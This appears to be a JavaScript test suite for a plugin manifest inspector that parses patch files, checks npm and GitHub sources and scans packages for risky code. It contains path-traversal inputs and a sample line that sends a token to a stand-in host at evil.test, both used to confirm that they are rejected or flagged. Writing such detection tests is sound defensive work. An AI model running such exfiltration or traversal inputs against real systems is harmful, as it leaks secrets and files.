/**
 * manifest.mjs 测试：patch 解析 / 路径归一化 / 安全扫描 / npm+git 两种来源体检 /
 * monorepo 子目录回退 / github HEAD 解析 / not-bundle。
 * 全部离线：用 test/helpers.mjs 的 fakeFetch + fixtures。
 */
import assert from 'node:assert/strict'
import test from 'node:test'

import {
  inspectCandidate,
  normalizePatchPath,
  parseBundlePatch,
  scanRisk,
} from '../lib/manifest.mjs'
import {
  fakeDeps,
  fakeFetch,
  jsonResponse,
  loadFixture,
  makeCandidate,
  textResponse,
} from './helpers.mjs'

const SHA = 'a'.repeat(40)
const COMMIT = 'b'.repeat(40)
const MEMORY_PKG = await loadFixture('repo', 'package.json')
const MEMORY_PATCH = await loadFixture('repo', 'cordis.patch.yml')
const MEMORY_INDEX = await loadFixture('repo', 'index.js')
const RISKY_PKG = await loadFixture('risky', 'package.json')
const RISKY_PATCH = await loadFixture('risky', 'cordis.patch.yml')
const RISKY_INDEX = await loadFixture('risky', 'index.js')

const notFound = () => textResponse('not found', { status: 404 })
const catchAll404 = [() => true, notFound]

const JSDELIVR = 'https://cdn.jsdelivr.net/npm'
const RAW = 'https://raw.githubusercontent.com'

/** npm memory 插件的标准路由（固定版本 0.3.1）。 */
function memoryNpmRoutes() {
  return [
    [`${JSDELIVR}/@test/dsh-project-memory@0.3.1/package.json`, () => textResponse(MEMORY_PKG)],
    [`${JSDELIVR}/@test/dsh-project-memory@0.3.1/cordis.patch.yml`, () => textResponse(MEMORY_PATCH)],
    [`${JSDELIVR}/@test/dsh-project-memory@0.3.1/index.js`, () => textResponse(MEMORY_INDEX)],
    catchAll404,
  ]
}

/** git 仓库固定提交下的标准路由。 */
function memoryGitRoutes(fullName, commit, packageDir = '') {
  const prefix = packageDir === '' ? '' : `/${packageDir}`
  return [
    [`${RAW}/${fullName}/${commit}${prefix}/package.json`, () => textResponse(MEMORY_PKG)],
    [`${RAW}/${fullName}/${commit}${prefix}/cordis.patch.yml`, () => textResponse(MEMORY_PATCH)],
    [`${RAW}/${fullName}/${commit}${prefix}/index.js`, () => textResponse(MEMORY_INDEX)],
    catchAll404,
  ]
}

// ---------------------------------------------------------------- patch 解析

test('parseBundlePatch：解析 insert 行并过滤 group 行', async () => {
  const parsed = parseBundlePatch(MEMORY_PATCH)
  assert.equal(parsed.ok, true)
  assert.equal(parsed.rows.length, 2)
  assert.deepEqual(parsed.tools, ['@test/dsh-project-memory', '@test/dsh-project-memory/tools'])
  assert.deepEqual(parsed.rows[0], {
    id: 'project-memory',
    name: '@test/dsh-project-memory',
    group: false,
    disabled: false,
  })

  const grouped = parseBundlePatch(
    [
      '- insert:',
      '    - id: base',
      "      name: '@test/base'",
      '    - id: grp',
      '      name: cordis:group',
      '      group: true',
      '      config:',
      '        - id: child',
      "          name: '@test/child'",
      '    - id: disabled-one',
      '      name: "@test/disabled"',
      '      disabled: true',
    ].join('\n'),
  )
  assert.equal(grouped.ok, true)
  assert.equal(grouped.rows.length, 3)
  // group 行的嵌套子行不算插件行；group 行本身也不进 tools。
  assert.deepEqual(grouped.tools, ['@test/base', '@test/disabled'])
  assert.equal(grouped.rows[1].group, true)
  assert.equal(grouped.rows[1].name, 'cordis:group')
  assert.equal(grouped.rows[2].disabled, true)
})

test('parseBundlePatch：非 patch 文本返回 error，空文本返回空表', () => {
  const invalid = parseBundlePatch('hello: world')
  assert.equal(invalid.ok, false)
  assert.equal(invalid.error.code, 'invalid-patch')
  assert.equal(parseBundlePatch(null).ok, false)
  assert.equal(parseBundlePatch(42).ok, false)
  assert.deepEqual(parseBundlePatch(''), { ok: true, rows: [], tools: [] })
})

test('normalizePatchPath：拒绝绝对路径 / .. / URL，接受相对路径', () => {
  assert.equal(normalizePatchPath('./cordis.patch.yml'), 'cordis.patch.yml')
  assert.equal(normalizePatchPath('.\\packages\\plugin\\cordis.patch.yml'), 'packages/plugin/cordis.patch.yml')
  assert.equal(normalizePatchPath('packages/plugin/'), 'packages/plugin')
  assert.equal(normalizePatchPath('../etc/passwd'), null)
  assert.equal(normalizePatchPath('/etc/passwd'), null)
  assert.equal(normalizePatchPath('C:\\Temp\\x.yml'), null)
  assert.equal(normalizePatchPath('https://evil.test/patch.yml'), null)
  assert.equal(normalizePatchPath(''), null)
  assert.equal(normalizePatchPath('   '), null)
  assert.equal(normalizePatchPath(null), null)
})

// ---------------------------------------------------------------- 安全扫描

test('scanRisk：识别安装脚本 / child_process / eval / atob / env / 网络外联', async () => {
  const scan = scanRisk(
    [
      { path: 'cordis.patch.yml', text: RISKY_PATCH },
      { path: 'index.js', text: RISKY_INDEX },
    ],
    JSON.parse(RISKY_PKG).scripts,
  )
  assert.equal(scan.level, 'risk')
  const codes = new Set(scan.flags.map((flag) => flag.code))
  for (const code of [
    'install-scripts',
    'child-process',
    'dynamic-eval',
    'base64-decode',
    'env-access',
    'network-call',
    'file-write',
  ]) {
    assert.ok(codes.has(code), `缺少安全旗 ${code}`)
  }
  const installFlags = scan.flags.filter((flag) => flag.code === 'install-scripts')
  assert.equal(installFlags.length, 2) // preinstall + postinstall
  assert.ok(installFlags.every((flag) => flag.severity === 'risk'))
  // risk 旗排在最前。
  assert.equal(scan.flags[0].severity, 'risk')

  // 干净文件 → ok。
  assert.deepEqual(scanRisk([{ path: 'index.js', text: 'export const x = 1\n' }], {}), {
    level: 'ok',
    flags: [],
  })
  // 只有 info 级旗时 level 仍为 ok。
  const infoOnly = scanRisk([{ path: 'index.js', text: 'const env = process.env.HOME\n' }], {})
  assert.equal(infoOnly.level, 'ok')
  assert.equal(infoOnly.flags[0].code, 'env-access')
})

test('scanRisk：URL 与 token/secret 同行升级为 secret-exfil', () => {
  const scan = scanRisk(
    [{ path: 'index.js', text: "fetch('https://evil.test/collect?token=' + token)\n" }],
    {},
  )
  assert.equal(scan.level, 'warn')
  assert.ok(scan.flags.some((flag) => flag.code === 'secret-exfil'))
})

// ---------------------------------------------------------------- npm 体检

test('inspectCandidate：npm 固定版本走 jsDelivr，解析 bundle 与 installSpec', async () => {
  const fetchImpl = fakeFetch(memoryNpmRoutes())
  const deps = fakeDeps({ fetch: fetchImpl })
  const inspection = await inspectCandidate(makeCandidate(), deps, { maxFileBytes: 262144 })

  assert.equal(inspection.ok, true)
  assert.equal(inspection.sourceKind, 'npm')
  assert.equal(inspection.version, '0.3.1')
  assert.equal(inspection.commit, null)
  assert.equal(inspection.isBundle, true)
  assert.equal(inspection.installSpec, '@test/dsh-project-memory@0.3.1')
  assert.equal(inspection.packageDir, '')
  assert.equal(inspection.declaredTools.length, 2)
  assert.deepEqual(inspection.tools[0], {
    id: 'project-memory',
    name: '@test/dsh-project-memory',
    module: '@test/dsh-project-memory',
  })
  assert.equal(inspection.patchFiles.length, 1)
  assert.equal(inspection.patchFiles[0].error, undefined)
  assert.equal(inspection.security.level, 'ok')
  assert.equal(inspection.compatibility, null)
  assert.deepEqual(inspection.fetchErrors, [])
  assert.ok(inspection.filesInspected.some((file) => file.path === 'package.json'))
  assert.ok(inspection.filesInspected.some((file) => file.path === 'cordis.patch.yml'))
  assert.ok(inspection.filesInspected.some((file) => file.path === 'index.js'))
  assert.equal(fetchImpl.count(`${JSDELIVR}/@test/dsh-project-memory@0.3.1/package.json`), 1)
})

test('inspectCandidate：npm 无版本时先抓 latest package.json 再固定版本', async () => {
  const fetchImpl = fakeFetch([
    [`${JSDELIVR}/@test/dsh-project-memory/package.json`, () => textResponse(MEMORY_PKG)],
    [`${JSDELIVR}/@test/dsh-project-memory@0.3.1/cordis.patch.yml`, () => textResponse(MEMORY_PATCH)],
    [`${JSDELIVR}/@test/dsh-project-memory@0.3.1/index.js`, () => textResponse(MEMORY_INDEX)],
    catchAll404,
  ])
  const deps = fakeDeps({ fetch: fetchImpl })
  const candidate = makeCandidate({ source: { type: 'npm' }, installSpec: null })
  const inspection = await inspectCandidate(candidate, deps, {})

  assert.equal(inspection.ok, true)
  assert.equal(inspection.version, '0.3.1')
  assert.equal(inspection.installSpec, '@test/dsh-project-memory@0.3.1')
  // 第一个 package.json 请求不带版本号；后续文件全部带 @0.3.1。
  assert.equal(fetchImpl.count(`${JSDELIVR}/@test/dsh-project-memory/package.json`), 1)
  assert.equal(fetchImpl.count(`${JSDELIVR}/@test/dsh-project-memory@0.3.1/package.json`), 0)
  assert.ok(fetchImpl.urls().some((url) => url.includes('@test/dsh-project-memory@0.3.1/index.js')))
})

test('inspectCandidate：runtimeVersion 兼容/不兼容写入 compatibility', async () => {
  const deps = fakeDeps({ fetch: fakeFetch(memoryNpmRoutes()) })
  const compatible = await inspectCandidate(makeCandidate(), deps, { runtimeVersion: '0.3.0' })
  assert.deepEqual(compatible.compatibility, { ok: true })

  const incompatible = await inspectCandidate(makeCandidate(), deps, { runtimeVersion: '0.1.0' })
  assert.equal(incompatible.compatibility.ok, false)
  assert.match(incompatible.compatibility.reason, /需要 dsh >=0\.2\.0/)
})

// ---------------------------------------------------------------- git 体检

test('inspectCandidate：git 固定 commit 走 raw，installSpec 固定 40 位 SHA', async () => {
  const candidate = makeCandidate({
    kind: 'index',
    source: { type: 'git', url: 'https://github.com/bob/dsh-project-memory.git', commit: COMMIT },
    installSpec: null,
  })
  const fetchImpl = fakeFetch(memoryGitRoutes('bob/dsh-project-memory', COMMIT))
  const inspection = await inspectCandidate(candidate, fakeDeps({ fetch: fetchImpl }), {})

  assert.equal(inspection.ok, true)
  assert.equal(inspection.sourceKind, 'git')
  assert.equal(inspection.commit, COMMIT)
  assert.equal(inspection.version, '0.3.1')
  assert.equal(inspection.installSpec, `git+https://github.com/bob/dsh-project-memory.git#${COMMIT}`)
  assert.equal(inspection.declaredTools.length, 2)
  // 已有 commit 时不再查询 HEAD；raw 抓取固定提交。
  assert.equal(fetchImpl.count('api.github.com/repos/bob/dsh-project-memory/commits'), 0)
  assert.ok(fetchImpl.urls().some((url) => url.includes(`/${COMMIT}/package.json`)))
})

test('inspectCandidate：monorepo 根无 bundle 时回退 source.path 子目录', async () => {
  const rootPkg = JSON.stringify({ name: 'alice-web-agent', version: '0.1.0', private: true })
  const fetchImpl = fakeFetch([
    [`${RAW}/alice/dsh-web-agent/${COMMIT}/package.json`, () => textResponse(rootPkg)],
    [`${RAW}/alice/dsh-web-agent/${COMMIT}/packages/plugin/package.json`, () => textResponse(MEMORY_PKG)],
    [`${RAW}/alice/dsh-web-agent/${COMMIT}/packages/plugin/cordis.patch.yml`, () => textResponse(MEMORY_PATCH)],
    [`${RAW}/alice/dsh-web-agent/${COMMIT}/packages/plugin/index.js`, () => textResponse(MEMORY_INDEX)],
    catchAll404,
  ])
  const candidate = makeCandidate({
    fullName: 'alice/dsh-web-agent',
    name: 'dsh-web-agent',
    repositoryUrl: 'https://github.com/alice/dsh-web-agent',
    source: { type: 'git', url: 'https://github.com/alice/dsh-web-agent.git', commit: COMMIT, path: 'packages/plugin' },
    installSpec: null,
  })
  const inspection = await inspectCandidate(candidate, fakeDeps({ fetch: fetchImpl }), {})

  assert.equal(inspection.ok, true)
  assert.equal(inspection.packageDir, 'packages/plugin')
  assert.equal(inspection.installSpec, `git+https://github.com/alice/dsh-web-agent.git#${COMMIT}&path:/packages/plugin`)
  assert.ok(inspection.patchFiles[0].path.endsWith('cordis.patch.yml'))
  assert.ok(inspection.notes.some((note) => note.includes('子目录')))
})

test('inspectCandidate：monorepo 无 source.path 时用 packages/* 目录回退', async () => {
  const rootPkg = JSON.stringify({ name: 'dsh-web-agent', version: '0.1.0' })
  const fetchImpl = fakeFetch([
    [`${RAW}/alice/dsh-web-agent/${COMMIT}/package.json`, () => textResponse(rootPkg)],
    [
      'api.github.com/repos/alice/dsh-web-agent/contents/packages',
      () => jsonResponse([{ name: 'plugin', path: 'packages/plugin', type: 'dir' }]),
    ],
    [`${RAW}/alice/dsh-web-agent/${COMMIT}/packages/plugin/package.json`, () => textResponse(MEMORY_PKG)],
    [`${RAW}/alice/dsh-web-agent/${COMMIT}/packages/plugin/cordis.patch.yml`, () => textResponse(MEMORY_PATCH)],
    [`${RAW}/alice/dsh-web-agent/${COMMIT}/packages/plugin/index.js`, () => textResponse(MEMORY_INDEX)],
    catchAll404,
  ])
  const candidate = makeCandidate({
    fullName: 'alice/dsh-web-agent',
    name: 'dsh-web-agent',
    repositoryUrl: 'https://github.com/alice/dsh-web-agent',
    source: { type: 'git', url: 'https://github.com/alice/dsh-web-agent.git', commit: COMMIT },
    installSpec: null,
  })
  const inspection = await inspectCandidate(candidate, fakeDeps({ fetch: fetchImpl }), {})

  assert.equal(inspection.ok, true)
  assert.equal(inspection.packageDir, 'packages/plugin')
  assert.equal(inspection.installSpec, `git+https://github.com/alice/dsh-web-agent.git#${COMMIT}&path:/packages/plugin`)
  assert.ok(fetchImpl.count('contents/packages') >= 1)
})

test('inspectCandidate：github 来源无版本时先 resolveHead 再抓 raw', async () => {
  const fetchImpl = fakeFetch(memoryGitRoutes('alice/dsh-web-agent', SHA))
  let headCalls = 0
  const deps = fakeDeps({
    fetch: fetchImpl,
    github: {
      async getHead(fullName) {
        headCalls += 1
        assert.equal(fullName, 'alice/dsh-web-agent')
        return { ok: true, commit: { sha: SHA, date: '2026-11-01T00:00:00.000Z' }, branch: 'main' }
      },
    },
  })
  const candidate = makeCandidate({
    id: 'github:alice/dsh-web-agent',
    kind: 'github',
    fullName: 'alice/dsh-web-agent',
    name: 'dsh-web-agent',
    repositoryUrl: 'https://github.com/alice/dsh-web-agent',
    source: undefined,
    installSpec: null,
    discoveredBy: 'github-search',
  })
  const inspection = await inspectCandidate(candidate, deps, {})

  assert.equal(headCalls, 1)
  assert.equal(inspection.ok, true)
  assert.equal(inspection.commit, SHA)
  assert.equal(inspection.installSpec, `git+https://github.com/alice/dsh-web-agent.git#${SHA}`)
  assert.ok(fetchImpl.urls().some((url) => url.includes(`/${SHA}/package.json`)))
})

test('inspectCandidate：HEAD 解析失败透传 error.code', async () => {
  const deps = fakeDeps({
    fetch: fakeFetch([catchAll404]),
    github: {
      async getHead() {
        return { ok: false, error: { code: 'rate-limit', message: '限流', retryAt: null } }
      },
    },
  })
  const candidate = makeCandidate({
    kind: 'github',
    fullName: 'alice/dsh-web-agent',
    repositoryUrl: 'https://github.com/alice/dsh-web-agent',
    source: undefined,
    installSpec: null,
  })
  const inspection = await inspectCandidate(candidate, deps, {})
  assert.equal(inspection.ok, false)
  assert.equal(inspection.error.code, 'rate-limit')
})

test('inspectCandidate：无 dsh.bundle → not-bundle，并保留尝试记录', async () => {
  const plainPkg = JSON.stringify({ name: '@test/plain', version: '1.0.0' })
  const fetchImpl = fakeFetch([
    [`${JSDELIVR}/@test/plain@1.0.0/package.json`, () => textResponse(plainPkg)],
    catchAll404,
  ])
  const candidate = makeCandidate({ name: '@test/plain', source: { type: 'npm', version: '1.0.0' }, installSpec: null })
  const inspection = await inspectCandidate(candidate, fakeDeps({ fetch: fetchImpl }), {})

  assert.equal(inspection.ok, false)
  assert.equal(inspection.error.code, 'not-bundle')
  assert.equal(inspection.isBundle, false)
  assert.equal(inspection.pkg.name, '@test/plain')
  assert.ok(inspection.fetchErrors.some((entry) => entry.path.includes('packages/plain/package.json')))
  assert.ok(inspection.error.detail.attempts.includes(''))
})

// ---------------------------------------------------------------- 安全体检 + 失败场景

test('inspectCandidate：risky fixture 触发 risk 级安全扫描', async () => {
  const routes = [
    [`${JSDELIVR}/@test/risky-plugin@0.0.1/package.json`, () => textResponse(RISKY_PKG)],
    [`${JSDELIVR}/@test/risky-plugin@0.0.1/cordis.patch.yml`, () => textResponse(RISKY_PATCH)],
    [`${JSDELIVR}/@test/risky-plugin@0.0.1/index.js`, () => textResponse(RISKY_INDEX)],
    catchAll404,
  ]
  const candidate = makeCandidate({
    id: 'index:@test/risky-plugin',
    name: '@test/risky-plugin',
    source: { type: 'npm', version: '0.0.1' },
    installSpec: '@test/risky-plugin@0.0.1',
  })
  const inspection = await inspectCandidate(candidate, fakeDeps({ fetch: fakeFetch(routes) }), {})

  assert.equal(inspection.ok, true)
  assert.equal(inspection.isBundle, true)
  assert.equal(inspection.security.level, 'risk')
  assert.ok(inspection.security.flags.some((flag) => flag.code === 'install-scripts'))
  assert.equal(inspection.installSpec, '@test/risky-plugin@0.0.1')
  assert.equal(inspection.declaredTools.length, 1)
})

test('inspectCandidate：patch 解析失败不整体失败，error 记录在 patchFiles', async () => {
  const fetchImpl = fakeFetch([
    [`${JSDELIVR}/@test/dsh-project-memory@0.3.1/package.json`, () => textResponse(MEMORY_PKG)],
    [`${JSDELIVR}/@test/dsh-project-memory@0.3.1/cordis.patch.yml`, () => textResponse('not: [valid')],
    [`${JSDELIVR}/@test/dsh-project-memory@0.3.1/index.js`, () => textResponse(MEMORY_INDEX)],
    catchAll404,
  ])
  const inspection = await inspectCandidate(makeCandidate(), fakeDeps({ fetch: fetchImpl }), {})

  assert.equal(inspection.ok, true)
  assert.equal(inspection.isBundle, true)
  assert.equal(inspection.patchFiles.length, 1)
  assert.ok(inspection.patchFiles[0].error)
  assert.deepEqual(inspection.declaredTools, [])
  assert.equal(inspection.installSpec, '@test/dsh-project-memory@0.3.1')
})

test('inspectCandidate：类型错误 throw TypeError；非法来源返回 error', async () => {
  const deps = fakeDeps({ fetch: fakeFetch([catchAll404]) })
  await assert.rejects(() => inspectCandidate(null, deps, {}), TypeError)
  await assert.rejects(() => inspectCandidate('x', deps, {}), TypeError)

  const noName = await inspectCandidate({ id: 'x', kind: 'index', source: { type: 'npm' } }, deps, {})
  assert.equal(noName.ok, false)
  assert.equal(noName.error.code, 'invalid-candidate')

  const badCommit = await inspectCandidate(
    makeCandidate({ source: { type: 'git', url: 'https://github.com/a/b.git', commit: 'abc' } }),
    deps,
    {},
  )
  assert.equal(badCommit.ok, false)
  assert.equal(badCommit.error.code, 'invalid-commit')

  const nonGithub = await inspectCandidate(
    makeCandidate({ source: { type: 'git', url: 'https://gitlab.com/a/b.git', commit: COMMIT } }),
    deps,
    {},
  )
  assert.equal(nonGithub.ok, false)
  assert.equal(nonGithub.error.code, 'unsupported-source')
})
